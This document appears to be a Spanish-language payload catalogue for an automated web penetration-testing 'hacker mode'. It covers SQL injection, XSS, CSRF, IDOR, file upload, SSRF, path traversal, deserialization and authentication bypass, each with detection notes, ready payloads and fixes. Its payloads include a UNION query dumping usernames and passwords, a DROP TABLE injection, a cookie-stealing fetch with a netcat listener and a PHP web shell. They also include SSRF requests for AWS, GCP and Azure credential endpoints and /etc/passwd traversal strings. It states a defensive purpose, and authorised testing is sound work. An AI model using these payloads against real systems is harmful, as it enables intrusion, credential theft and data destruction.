# Patrones de Ataque — Catálogo para Modo Hacker

> Catálogo curado de patrones que el modo hacker prueba activamente. Cada patrón incluye: detección, payload típico, confirmación de éxito, fix.

---

## 1. SQL Injection

### 1.1 Error-based
**Detección**: response incluye stack trace MySQL/PostgreSQL/SQL Server.

**Payloads**:
```
'
"
\'
"' OR '1'='1
admin'--
1' AND 1=CONVERT(int, (SELECT @@version))--
```

**Confirmación**: respuesta cambia entre payload válido e inválido, o expone errores SQL.

**Fix**: PDO `prepare()` + `execute([])`.

### 1.2 Time-based blind
**Payload**:
```sql
'; SELECT SLEEP(5)-- 
1' AND IF(1=1, SLEEP(3), 0)-- 
1) AND SLEEP(3)-- -
```

**Confirmación**: response time delta > 3s consistente.

### 1.3 Boolean-based blind
**Payload**:
```
' AND 1=1-- 
' AND 1=2-- 
```

**Confirmación**: response distinta (HTTP code, contenido, longitud).

### 1.4 UNION-based
**Payload**:
```sql
' UNION SELECT 1,2,3-- 
' UNION SELECT NULL,username,password FROM users-- 
' UNION SELECT 1,table_name,3 FROM information_schema.tables-- 
```

### 1.5 Second-order
- Inyección almacenada en BD que se ejecuta en otro contexto.
- Más difícil de detectar.
- Probar guardar `'; DROP TABLE x;-- ` en perfil y ver si rompe el siguiente uso.

---

## 2. XSS

### 2.1 Reflejado
**Payload básico**:
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
javascript:alert(1)
```

**Confirmación**: payload se ejecuta en respuesta del servidor.

### 2.2 Almacenado
- Mismos payloads pero en campos persistentes (comentarios, perfil, mensajes).
- Confirmar viendo el contenido como otro usuario.

### 2.3 DOM-based
- Payload se ejecuta del lado del cliente sin participación del servidor.
- Detectar buscando `document.write`, `innerHTML`, `eval`, `setTimeout(string)`, `location.hash`.

### 2.4 Polyglots
```
javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>
```

### 2.5 Confirmación con listener
```html
<img src=x onerror="fetch('http://127.0.0.1:9999/x?c='+document.cookie)">
```
Operador corre listener local `python3 -m http.server 9999` o `nc -l 9999` y confirma exfil.

---

## 3. CSRF

### 3.1 Test básico
1. Login como user A
2. Otra pestaña, otra origen
3. Enviar POST a endpoint state-changing
4. Si éxito → vulnerable

### 3.2 Bypass de tokens débiles
- Token reutilizable entre sesiones → vulnerable
- Token predecible (incremento, timestamp) → vulnerable
- Solo en GET, no en POST → vulnerable

### 3.3 SameSite bypass
- Si cookie sin SameSite → vulnerable a CSRF cross-origin
- Si SameSite=Lax → vulnerable solo a POST top-level (no XHR)

---

## 4. IDOR (Insecure Direct Object Reference)

### 4.1 Mapeo
- Listar todos los endpoints con `id` en URL o body
- Para cada uno: ¿se valida ownership?

### 4.2 Probar
1. Crear cuenta A y B en la app
2. Como A, identificar URLs propias (`/orders/123`)
3. Cambiar ID a otro probable (`/orders/124`)
4. Si responde con datos de B → vulnerable

### 4.3 Variantes
- IDs predecibles (consecutivos)
- IDs en hidden fields
- IDs en cookies (manipulables)
- IDs en JWT (cambiar payload + bypass de firma)

---

## 5. File Upload

### 5.1 Bypass de validación cliente
- Si solo valida en JS → desactivar JS y subir
- Si valida solo `accept=image/*` → ignorar

### 5.2 Bypass por extensión doble
```
shell.php.jpg
shell.jpg.php
shell.phtml
shell.phP
shell.pht
shell.phar
shell.inc
.htaccess (con AddType o SetHandler)
```

### 5.3 Bypass MIME
- Subir PHP con `Content-Type: image/jpeg` → si valida solo `$_FILES['type']` (cliente-controlado) → bypass.

### 5.4 Magic bytes
- PNG: `89 50 4E 47` al inicio, luego payload PHP.
- Si valida bytes pero no contenido completo → bypass.

### 5.5 Path traversal en filename
```
../../../var/www/html/shell.php
..\..\..\windows\system32\shell.php
```

### 5.6 Detectar webroot
- Buscar `phpinfo()` para encontrar ruta
- Probar rutas comunes: `/var/www/html/`, `/home/USER/public_html/`

### 5.7 RCE final
- Si upload+ejecución funciona → uploadear `<?php system($_GET['c']); ?>` y `?c=id`

---

## 6. SSRF

### 6.1 Targets
```
http://127.0.0.1:22       # SSH
http://127.0.0.1:6379     # Redis
http://127.0.0.1:11211    # Memcached
http://localhost:8080     # Admin internos
http://169.254.169.254/latest/meta-data/  # AWS metadata
http://metadata.google.internal/computeMetadata/v1/  # GCP metadata
http://[::1]              # IPv6 loopback
http://0.0.0.0
```

### 6.2 Wrappers PHP
```
file:///etc/passwd
file:///c:/windows/win.ini
php://filter/convert.base64-encode/resource=index.php
phar://uploaded.jpg     # gadget chain potencial
data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==
gopher://127.0.0.1:6379/_FLUSHALL  # Redis exploit
```

### 6.3 Bypass blacklist
```
http://0177.0.0.1          # octal
http://2130706433          # decimal
http://0x7f000001          # hex
http://localtest.me        # DNS resuelve a 127.0.0.1
http://xip.io / sslip.io   # DNS rebinding
http://[::ffff:127.0.0.1]  # IPv4-mapped IPv6
```

---

## 7. Path Traversal / LFI

### 7.1 Linux
```
../etc/passwd
../../etc/passwd
../../../../../../../../etc/passwd
....//....//etc/passwd
..%2f..%2fetc%2fpasswd
..%252f..%252fetc%252fpasswd
%2e%2e/%2e%2e/etc/passwd
```

### 7.2 Windows
```
..\..\..\windows\win.ini
..%5c..%5cwindows%5cwin.ini
```

### 7.3 Null byte (PHP < 5.3)
```
shell.php%00.jpg
```

### 7.4 LFI a RCE
- Vía log poisoning: inyectar `<?php phpinfo(); ?>` en User-Agent, luego LFI `/var/log/apache2/access.log`.
- Vía session: escribir en sesión, LFI a `/var/lib/php/sessions/sess_xxx`.
- Vía `/proc/self/environ` (versiones antiguas).

---

## 8. Deserialization

### 8.1 PHP
**Payload**: serializar objeto con gadget chain conocida.

**Detección**:
- Función `unserialize($_*)` en código
- Cookies con datos serializados (`a:2:{...}`)
- Parámetros POST con datos serializados

**Herramientas**: `phpggc` (gadget chains pre-construidas para Laravel, Symfony, Monolog, Guzzle).

**Confirmación**: ejecutar payload que abra conexión back o cause delay.

### 8.2 PHAR deserialization
- Upload `.phar` renombrado a `.jpg`
- LFI o `file_exists()` sobre `phar://uploaded.jpg`
- Trigger deserialization si gadget chain disponible.

---

## 9. Auth Bypass

### 9.1 JWT
- `alg: none` aceptado → bypass firma
- Secreto débil (`secret`, `123456`) → crackable
- `alg: RS256` cambiado a `HS256` con clave pública como secreto → bypass

### 9.2 Logic flaws
- Endpoint admin sin verificación de rol
- Verificación solo client-side
- Race conditions en checks
- Password reset que no invalida token al usar

### 9.3 Session fixation
- App acepta SESSID en URL
- App no regenera SESSID en login

---

## 10. Information Disclosure

### 10.1 Archivos probables
```
/.env
/.env.local
/.env.production
/.env.old
/.env.bak
/.git/HEAD
/.git/config
/.git/index
/wp-config.php~
/wp-config.php.bak
/wp-config.old
/composer.json
/composer.lock
/package.json
/package-lock.json
/backup.sql
/db.sql
/dump.sql
/database.sql
/phpinfo.php
/info.php
/test.php
/_profiler/
/server-status
/server-info
/.DS_Store
/.idea/workspace.xml
/.vscode/settings.json
```

### 10.2 Verbose errors
- Trigger payload inválido → ¿devuelve stack trace?
- `?debug=1`, `?XDEBUG_SESSION_START=1`
- Si Symfony: `/_profiler` o `?_profiler_open=1`
- Si Laravel: pantalla Ignition con env

### 10.3 Git exposure
- `/.git/HEAD` accesible → `git-dumper` reconstruye repo completo

---

## 11. Race Conditions (mención, sin auto-explotar)

- Compra con descuento aplicable 1 vez → enviar 100 requests concurrentes
- Verificación + acción en pasos separados sin lock
- Generación + uso de token sin atomicidad

**No probar automáticamente** — requiere infra de carga, fácil de causar problemas.

---

## 12. Brute Force (light only)

### 12.1 Login
- 10 intentos rápidos con passwords comunes (`admin`, `password`, `123456`, `qwerty`, `letmein`)
- Si **no hay bloqueo** después de 10 → hallazgo
- **Máximo 20 intentos** — sino se considera DoS

### 12.2 Password reset
- ¿Email de reset enumera usuarios? (mensaje distinto si user existe)
- ¿Token de reset es brute-forceable?

### 12.3 Enumeration
- `/api/users/1`, `/2`, `/3` → ¿hay endpoint que enumera?
- Login: ¿"usuario no existe" vs "contraseña incorrecta"? → enumeration

---

## 13. SSRF a metadata cloud (alta severidad)

**AWS EC2 IMDSv1**:
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
```

**GCP**:
```
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```
(requiere header `Metadata-Flavor: Google`)

**Azure**:
```
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```
(requiere header `Metadata: true`)

Si SSRF llega → potencialmente exfil credenciales cloud → toma de toda la infraestructura.

---

## 14. CSP bypass (XSS con CSP)

- `script-src 'unsafe-inline'` → CSP no protege
- `script-src 'self'` + permite JSONP → bypass vía endpoint JSONP
- `script-src 'self'` + permite upload de JS → bypass

---

## 15. Detección de WAF

Antes de probar payloads complejos, identificar WAF:
- Header `Server: cloudflare`
- Cookie `__cfduid`
- Error 403 con payloads obvios

**No bypassear WAF en pruebas defensivas** — es una capa adicional legítima. Documentar su presencia.

---

**Importante**: este catálogo es para uso defensivo en sistemas propios. Su uso contra sistemas ajenos sin autorización constituye delito.
